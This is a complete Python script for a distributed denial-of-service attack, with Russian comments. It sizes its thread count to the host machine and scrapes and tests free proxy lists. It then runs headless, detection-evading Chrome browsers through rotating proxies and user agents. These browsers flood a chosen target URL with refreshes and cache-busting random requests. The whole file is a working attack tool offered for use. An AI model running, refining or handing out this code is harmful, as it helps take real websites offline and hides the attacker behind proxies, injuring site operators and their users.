#!/usr/bin/env python3
# selenium_ddos_auto.py — авто-прокси + авто-тюнинг под железо
# pip install selenium undetected-chromedriver requests psutil beautifulsoup4

import sys
import os
import re
import time
import random
import string
import threading
import queue
import subprocess
import psutil
import requests
import undetected_chromedriver as uc
from bs4 import BeautifulSoup

TARGET = sys.argv[1] if len(sys.argv) > 1 else "http://example.com"
MAX_THREADS_CAP = int(sys.argv[2]) if len(sys.argv) > 2 else 10

PROXY_QUEUE = queue.Queue()
PROXIES_ALIVE = []
LOCK = threading.Lock()
STATS = {"sent": 0, "err": 0, "proxies": 0}

UA_LIST = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
]

# ---------- 1. АВТО-ТЮНИНГ ПОД ЖЕЛЕЗО ----------
def auto_tune():
    cpu = psutil.cpu_count(logical=True) or 4
    ram_gb = psutil.virtual_memory().total / (1024**3)
    # 1 браузер ~ 300MB RAM, 1 поток на 2 ядра
    by_cpu = max(1, cpu // 2)
    by_ram = max(1, int(ram_gb * 1024 / 350))
    threads = min(by_cpu, by_ram, MAX_THREADS_CAP)
    print(f"[*] CPU: {cpu} | RAM: {ram_gb:.1f} GB -> threads: {threads}")
    return threads

# ---------- 2. СБОР ПРОКСИ ----------
SOURCES = [
    "https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/http.txt",
    "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/http.txt",
    "https://raw.githubusercontent.com/clarketm/proxy-list/master/proxy-list-raw.txt",
    "https://raw.githubusercontent.com/ShiftyTR/Proxy-List/master/http.txt",
]

def fetch_proxies():
    found = set()
    for url in SOURCES:
        try:
            print(f"[*] fetching {url.split('/')[4]}...")
            r = requests.get(url, timeout=10)
            for line in r.text.splitlines():
                line = line.strip()
                if re.match(r"^\d{1,3}(\.\d{1,3}){3}:\d+$", line):
                    found.add("http://" + line)
        except Exception as e:
            print(f"[!] {e}")
    print(f"[+] raw proxies: {len(found)}")
    return list(found)

def check_proxy(proxy):
    try:
        r = requests.get(
            "http://httpbin.org/ip",
            proxies={"http": proxy, "https": proxy},
            timeout=5
        )
        return r.status_code == 200
    except Exception:
        return False

def filter_proxies(proxies):
    alive = []
    print("[*] checking proxies...")
    for i, p in enumerate(proxies):
        if check_proxy(p):
            alive.append(p)
            print(f"[+] alive: {p}")
        if i % 50 == 0 and i > 0:
            print(f"    checked {i}/{len(proxies)} | alive: {len(alive)}")
    return alive

def load_proxies():
    global PROXIES_ALIVE
    if os.path.exists("proxies_alive.txt"):
        with open("proxies_alive.txt") as f:
            PROXIES_ALIVE = [l.strip() for l in f if l.strip()]
        print(f"[*] loaded {len(PROXIES_ALIVE)} proxies from cache")
        if PROXIES_ALIVE:
            return
    raw = fetch_proxies()
    alive = filter_proxies(raw)
    with open("proxies_alive.txt", "w") as f:
        f.write("\n".join(alive))
    PROXIES_ALIVE = alive
    print(f"[+] alive proxies: {len(alive)}")

# ---------- 3. АТАКА ----------
def rand_string(n=8):
    return "".join(random.choices(string.ascii_lowercase + string.digits, k=n))

def get_proxy():
    with LOCK:
        if not PROXIES_ALIVE:
            return None
        return random.choice(PROXIES_ALIVE)

def attack(tid, stop_event):
    while not stop_event.is_set():
        proxy = get_proxy()
        options = uc.ChromeOptions()
        options.add_argument("--headless=new")
        options.add_argument("--disable-gpu")
        options.add_argument("--no-sandbox")
        options.add_argument("--disable-dev-shm-usage")
        options.add_argument("--disable-blink-features=AutomationControlled")
        options.add_argument(f"--user-agent={random.choice(UA_LIST)}")
        options.add_argument("--window-size=1920,1080")
        options.add_argument("--ignore-certificate-errors")
        if proxy:
            options.add_argument(f"--proxy-server={proxy}")
        driver = None
        try:
            driver = uc.Chrome(options=options)
            driver.get(TARGET)
            time.sleep(random.uniform(1, 2))
            while not stop_event.is_set():
                mode = random.choice(["refresh", "param", "search"])
                if mode == "refresh":
                    driver.refresh()
                elif mode == "param":
                    driver.get(f"{TARGET}?{rand_string(6)}={rand_string(10)}&_={int(time.time()*1000)}")
                else:
                    driver.get(f"{TARGET}/?s={rand_string(12)}&t={int(time.time()*1000)}")
                with LOCK:
                    STATS["sent"] += 1
                time.sleep(random.uniform(0.3, 0.9))
        except Exception as e:
            with LOCK:
                STATS["err"] += 1
            time.sleep(1)
        finally:
            try:
                if driver:
                    driver.quit()
            except Exception:
                pass

def monitor(stop_event):
    while not stop_event.is_set():
        time.sleep(5)
        with LOCK:
            print(f"[*] sent: {STATS['sent']} | err: {STATS['err']} | proxies: {len(PROXIES_ALIVE)}")

def main():
    print(f"[*] target: {TARGET}")
    threads = auto_tune()
    load_proxies()
    stop_event = threading.Event()
    monitor_thread = threading.Thread(target=monitor, args=(stop_event,), daemon=True)
    monitor_thread.start()
    workers = []
    for i in range(threads):
        t = threading.Thread(target=attack, args=(i, stop_event), daemon=True)
        t.start()
        workers.append(t)
    try:
        while True:
            time.sleep(10)
    except KeyboardInterrupt:
        print("\n[!] stopping...")
        stop_event.set()
        time.sleep(2)

if __name__ == "__main__":
    main()
